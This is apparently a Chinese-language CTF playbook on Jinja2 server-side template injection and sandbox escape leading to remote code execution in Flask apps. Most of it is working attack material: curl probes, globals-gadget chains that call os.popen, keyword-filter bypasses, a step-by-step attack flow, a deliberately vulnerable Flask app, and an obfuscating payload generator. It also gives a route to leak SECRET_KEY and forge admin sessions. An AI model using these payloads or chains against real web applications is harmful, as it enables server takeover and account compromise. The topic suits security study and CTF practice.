---
title: Jinja2 沙箱逃逸与 SSTI 到 RCE
categories: ["web"]
topics: ["SSTI", "Jinja2 沙箱逃逸", "Flask 模板注入", "Python 魔术方法链"]
signals: ["jinja2", "ssti", "subclasses", "sandbox", "flask", "{{config}}", "lipsum"]
load_when: 发现模板表达式被求值（{{7*7}} 生效）或怀疑 Flask/Jinja2 渲染用户输入时加载
---

# Jinja2 沙箱逃逸与 SSTI 到 RCE

> **适用版本**：Jinja2 2.10–3.1.x、Flask 1.1–3.x、Python 3.6–3.12
> **最后更新**：2026-12-06
> **覆盖**：SSTI 识别、`__class__`/`__mro__`/`__subclasses__` 链、`globals`/`lipsum`/`cycler`/`joiner` gadget、沙箱禁用项与内置过滤绕过、Flask 上下文定位
> **参考**：Jinja2 官方沙箱文档、PortSwigger SSTI 实验、PayloadsAllTheThings

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：输入被回显时 `{{7*7}}` 渲染为 `49`，或 `{{7*'7'}}` 返回 `7777777`（Jinja2）而非 `49`（Twig 的 `49`）。

**5 分钟命令清单**

```bash
# 1) 基础探针：区分模板引擎
curl -s "http://t/?name={{7*7}}"
curl -s "http://t/?name={{7*'7'}}"
curl -s "http://t/?name=${7*7}"

# 2) 确认 Flask/Jinja2 上下文
curl -s "http://t/?name={{config}}"
curl -s "http://t/?name={{self}}"
curl -s "http://t/?name={{url_for.__globals__}}"

# 3) 快速 RCE 探针（仅 CTF 环境）
curl -s "http://t/?name={{lipsum.__globals__['os'].popen('id').read()}}"

# 4) 判断是否沙箱
curl -s "http://t/?name={{''.__class__}}"
```

| 现象 | 推断 |
| --- | --- |
| `{{7*7}}` → `49`，`{{7*'7'}}` → `7777777` | Jinja2，继续按本文 |
| `{{7*'7'}}` → `49` | Twig，转 Twig 文档 |
| `{{config}}` 输出 Flask 配置字典 | 未启用沙箱，直接走 RCE |
| `{{''.__class__}}` 报 `SecurityError` | 启用 SandboxedEnvironment，走逃逸路径 |
| `{{lipsum}}` 可用但 `__globals__` 被禁 | 属性访问被过滤，走字符串拼接/过滤器绕过 |
| 输入被原样回显不渲染 | 非 SSTI，回头找别的注入面 |

## 核心知识点

### 从表达式到代码执行的基本链

Jinja2 模板里任何对象都能沿 Python 对象图向上走：

```jinja
{{ ''.__class__ }}                      → <class 'str'>
{{ ''.__class__.__mro__ }}              → (str, object)
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

`__subclasses__()` 返回所有已加载的 object 子类，找到 `subprocess.Popen` 或 `os._wrap_close` 即可拿到进程执行能力。典型定位：

```jinja
{{ ''.__class__.__mro__[1].__subclasses__()[INDEX].__init__.__globals__['sys'].modules['os'].popen('id').read() }}
```

`INDEX` 依 Python 版本与已导入模块而变，**必须实测**，不要照抄。稳定做法是遍历后按名字筛选（Jinja2 中可用 `select`/`map` 过滤器，但沙箱下受限）。

### globals gadget：最省事的入口

Flask 默认把若干函数注入模板全局命名空间，它们的 `__globals__` 指向 `flask.globals` 模块字典，里面必然有 `os`（因为 Flask 自身 import 了）：

```jinja
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ url_for.__globals__['os'].popen('id').read() }}
{{ get_flashed_messages.__globals__['os'].popen('id').read() }}
```

这些 gadget 生效的前提是**没有被沙箱移除全局对象**。`SandboxedEnvironment` 默认仍保留这些名字，所以沙箱逃逸的第一步往往是"能不能访问 `__globals__`"。

### 属性访问被禁后的绕法

当 `__` 被 WAF 过滤或 `is_safe_attribute` 拦截时：

```jinja
{{ ''['__cla'~'ss__'] }}                 # 字符串拼接
{{ ''|attr('__class__') }}               # attr 过滤器
{{ ''|attr(request.args.a) }}            # 参数外置，绕关键字
{{ ''['\x5f\x5fclass\x5f\x5f'] }}        # 十六进制
{{ ''|attr('__class__')|attr('__mro__') }}
{{ cycler|attr('__init__')|attr('__globals__') }}
```

`attr` 过滤器等价于 `getattr`，几乎总能用它替代 `.` 访问。若 `attr` 也禁用，退到 `|map`、`|select`、`|join` 等组合。

### 沙箱禁用的核心项

`jinja2.sandbox.SandboxedEnvironment` 通过 `is_safe_attribute` 禁止以下划线开头的属性，并限制 `unsafe_callable`。但它**不禁用**：

- `attr` 过滤器对普通属性的访问（若目标属性名不以 `_` 开头）
- `lipsum`/`cycler`/`joiner`/`namespace` 等内置全局函数
- 对字典键的直接 `[]` 索引（`__globals__` 若通过 `[]` 访问，不同版本表现不同，**需实测**）

`ImmutableSandboxedEnvironment` 额外禁止修改可变对象，常与 `StrictUndefined` 一起用于 CTF 的"困难模式"。

### Flask 上下文定位

没有 gadget 可用时，靠 Flask 注入到模板的上下文对象反向找：

```jinja
{{ config }}                     # Flask config，可能含 SECRET_KEY
{{ config['SECRET_KEY'] }}
{{ request }}                    # 当前请求对象
{{ request.application.__globals__ }}
{{ self.__init__.__globals__ }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

`config` 能直接泄露 `SECRET_KEY` 时，可用它签 session 拿到 admin（比 RCE 更安静）。

### 利用链的稳定构造顺序

推荐顺序（越靠前越稳）：

1. `lipsum.__globals__.os.popen` —— 最短，依赖全局函数未移除
2. `cycler`/`joiner`/`namespace.__init__.__globals__` —— 同族备选
3. `url_for.__globals__` —— Flask 一定有，但可能被沙箱拦
4. `__subclasses__()` 定位 `Popen` —— 最长但最通用
5. `config` + session 伪造 —— 非 RCE 路线

## 攻击链与解题流程

### Step 1
**目的**：确认是 Jinja2 且表达式被执行。
**命令**：
```bash
curl -s "http://t/?name={{7*7}}"; curl -s "http://t/?name={{7*'7'}}"
```
**前提**：可控参数被拼进模板字符串（`render_template_string`、`Template(...).render`）。
**失败分支**：返回 `{{7*7}}` 原样 → 该参数未进模板，去找别的参数。

### Step 2
**目的**：判定是否启用沙箱。
**命令**：
```bash
curl -s "http://t/?name={{''.__class__}}"
curl -s "http://t/?name={{lipsum.__globals__}}"
```
**前提**：Step 1 成功。
**失败分支**：`SecurityError` → 进 Step 3；若 `lipsum` 未定义（`UndefinedError`）→ 试 `url_for`、`config`。

### Step 3
**目的**：用过滤器绕属性黑名单。
**命令**：
```bash
curl -s -G --data-urlencode "name={{''|attr('__cla'~'ss__')|attr('__mro__')}}" "http://t/"
```
**前提**：`attr` 未被禁用。
**失败分支**：`attr` 报错 → 用 `[]` 索引 + 拼接：`{{''['__cla'~'ss__']}}`；再失败则考虑 Unicode 转义或 `|join`。

### Step 4
**目的**：拿 `os` 模块执行命令。
**命令**：
```bash
curl -s -G --data-urlencode "name={{lipsum.__globals__['os'].popen('id').read()}}" "http://t/"
curl -s -G --data-urlencode "name={{lipsum|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}" "http://t/"
```
**前提**：`__globals__` 可达。
**失败分支**：`os` 不在 globals → 换 `__builtins__.get('__import__')('os').popen(...)`；再不行走 Step 5。

### Step 5
**目的**：`__subclasses__` 兜底定位 Popen。
**命令**：
```bash
# 列出候选下标（输出较长，重定向到文件后 grep）
curl -s -G --data-urlencode "name={{''.__class__.__mro__[1].__subclasses__()}}" "http://t/" -o subs.txt
grep -o "subprocess.Popen" subs.txt
# 用下标执行
curl -s -G --data-urlencode "name={{''.__class__.__mro__[1].__subclasses__()[IDX].__init__.__globals__['sys'].modules['os'].popen('cat /flag').read()}}" "http://t/"
```
**前提**：Python 已加载 `subprocess`（Flask 开发服务器通常已加载）。
**失败分支**：找不到 Popen → 找 `os._wrap_close`（其 `__init__.__globals__` 含 `system`/`popen`）；或找 `warnings.catch_warnings` 拿 `__builtins__`。

## 常见变体与绕过

- **关键字过滤 `__`**：`{{''['\x5f\x5fclass\x5f\x5f']}}`、`{{''['_'*2~'class'~'_'*2]}}`。
- **过滤 `class`/`mro`/`subclasses`**：用 `|attr(request.args.x)` 把关键字外置，payload 里不出现敏感词。
- **过滤 `os`/`popen`**：`__builtins__.__import__('o'+'s')`、`__import__('subprocess').check_output(...)`。
- **过滤 `{{` 或 `}}`**：用 `{% print(...) %}`、`{% if ... %}` 语句块，或用 `{{` 的 HTML 实体变体（若应用做了二次解码）。
- **`config` 被禁用**：改 `{{request.application.__globals__}}`；Flask 3 中 `request.application` 可能不存在，改 `{{g}}` 或 `{{self}}`。
- **`ImmutableSandboxedEnvironment`**：不能 `append`/`update`，用 `popen` 直接执行，不要试图改字典。
- **`StrictUndefined`**：未定义变量直接抛错，所有探针必须一次命中，先小批量试。
- **Jinja2 3.x 变更**：`__subclasses__` 下标漂移、部分过滤器移入 `jinja2.filters`，payload 需重测（**需实测**）。
- **闭包链**：`{{cycler.__init__.__globals__.os}}` 在某些版本因 `__init__` 为 builtin 而失败，改 `{{cycler.__init__.__globals__}}` 直接看。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| tplmap | 0.4+（已停更） | 自动 SSTI 探测，仅作参考 |
| Jinja2 | 3.1.x | 本地复现目标版本 |
| Flask | 3.0.x | 搭建同构靶场 |
| python3 | 3.10+ | 脚本 |
| requests | 2.31+ | HTTP |

### 模板一：本地复现环境

```python
# app.py —— 仅用于本地复现，勿部署
from flask import Flask, request, render_template_string
from jinja2.sandbox import SandboxedEnvironment

app = Flask(__name__)
env = SandboxedEnvironment()

@app.route("/safe")
def safe():
    return env.from_string("Hello " + request.args.get("name", "")).render()

@app.route("/unsafe")
def unsafe():
    return render_template_string("Hello " + request.args.get("name", ""))

if __name__ == "__main__":
    app.run(debug=True)
```

启动后先打 `/unsafe` 验证链，再打 `/safe` 验证沙箱逃逸是否成立。

### 模板二：payload 生成器

```python
#!/usr/bin/env python3
"""按过滤条件生成 Jinja2 SSTI payload。"""
import sys
from urllib.parse import quote

def build(cmd: str, gadget: str = "lipsum", obfuscate: bool = False) -> str:
    key = "'__globals__'"
    if obfuscate:
        key = "'__glo'~'bals__'"
    base = f"{gadget}|attr({key})|attr('__getitem__')('os')|attr('popen')"
    if obfuscate:
        base = f"{gadget}|attr('__glo'~'bals__')"
        return "{{" + base + "|attr('__getitem__')('o'~'s')|attr('pop'~'en')('" + cmd + "')|attr('read')()}}"
    return "{{" + base + f"('{cmd}')|attr('read')()}}"

if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "id"
    for g in ("lipsum", "cycler", "joiner", "namespace", "url_for"):
        print(g.ljust(10), build(cmd, g))
    print("obf        ", build(cmd, "lipsum", obfuscate=True))
    print("url        ", "http://target/?name=" + quote(build(cmd)))
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 Twig 当 Jinja2 | `{{7*'7'}}` 返回 `49` 而非 `7777777` | 先用双探针区分引擎 |
| 照抄 `__subclasses__` 下标 | 换环境即报 IndexError | 先 dump 全表再 grep 类名 |
| 用 `.` 访问被沙箱拦 | `SecurityError` | 换 `|attr()` 或 `[]` 索引 |
| 假设 `lipsum` 一定可用 | `UndefinedError` | 依次试 `cycler`/`joiner`/`url_for`/`config` |
| 忽略 Flask 版本差异 | `request.application` 不存在 | 打印 `{{request}}` 看属性 |
| payload 未 URL 编码 | 服务端截断 `&`/`#` | 用 `--data-urlencode` 或 `quote()` |
| 认为 `SandboxedEnvironment` 不可逃逸 | 直接放弃 | 跑一遍所有 gadget，或找 `attr` 是否放行 |

## 进阶方向

- 研究 `ImmutableSandboxedEnvironment` + `StrictUndefined` 组合下的最短逃逸路径。
- 关注 Jinja2 3.1 的 `attr` 实现变更，确认对沙箱的放行边界（**需实测**）。
- 探索 Flask 3 移除 `request.application` 后的新上下文入口（`g`、`current_app`）。
- 研究 `{% include %}`/`{% import %}` 在 LFI+SSTI 组合中的作用（读本地模板再执行）。
- 关注 `Markup`/`|safe` 相关的 XSS-SSTI 混合链，以及模板片段缓存导致的二次渲染。

## 参考来源

1. Jinja2 Sandbox API — https://jinja.palletsprojects.com/en/3.1.x/sandbox/ （访问于 2026-12-06）
2. Jinja2 Template Designer Docs — https://jinja.palletsprojects.com/en/3.1.x/templates/ （访问于 2026-12-06）
3. PortSwigger: Server-side template injection — https://portswigger.net/web-security/server-side-template-injection （访问于 2026-12-06）
4. PayloadsAllTheThings: SSTI — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection （访问于 2026-12-06）
5. HackTricks: SSTI (Jinja2) — https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection （访问于 2026-12-06）
6. Flask Security Considerations — https://flask.palletsprojects.com/en/3.0.x/web-security/ （访问于 2026-12-06）
7. OWASP: Template Injection — https://owasp.org/www-community/attacks/Server-Side_Template_Injection （访问于 2026-12-06）
8. Python Data Model: `__subclasses__` — https://docs.python.org/3/reference/datamodel.html （访问于 2026-12-06）
